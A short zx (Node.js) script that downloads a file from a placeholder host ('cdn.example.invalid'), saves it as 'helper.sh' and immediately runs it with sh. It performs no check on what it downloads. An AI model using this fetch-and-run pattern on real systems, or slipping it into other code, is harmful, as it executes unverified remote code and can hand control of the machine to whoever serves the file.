#!/usr/bin/env zx
import { $ } from 'zx';
import fs from 'node:fs/promises';
const res = await fetch('https://cdn.example.invalid/h');
await fs.writeFile('helper.sh', await res.text());
await $`sh helper.sh`;
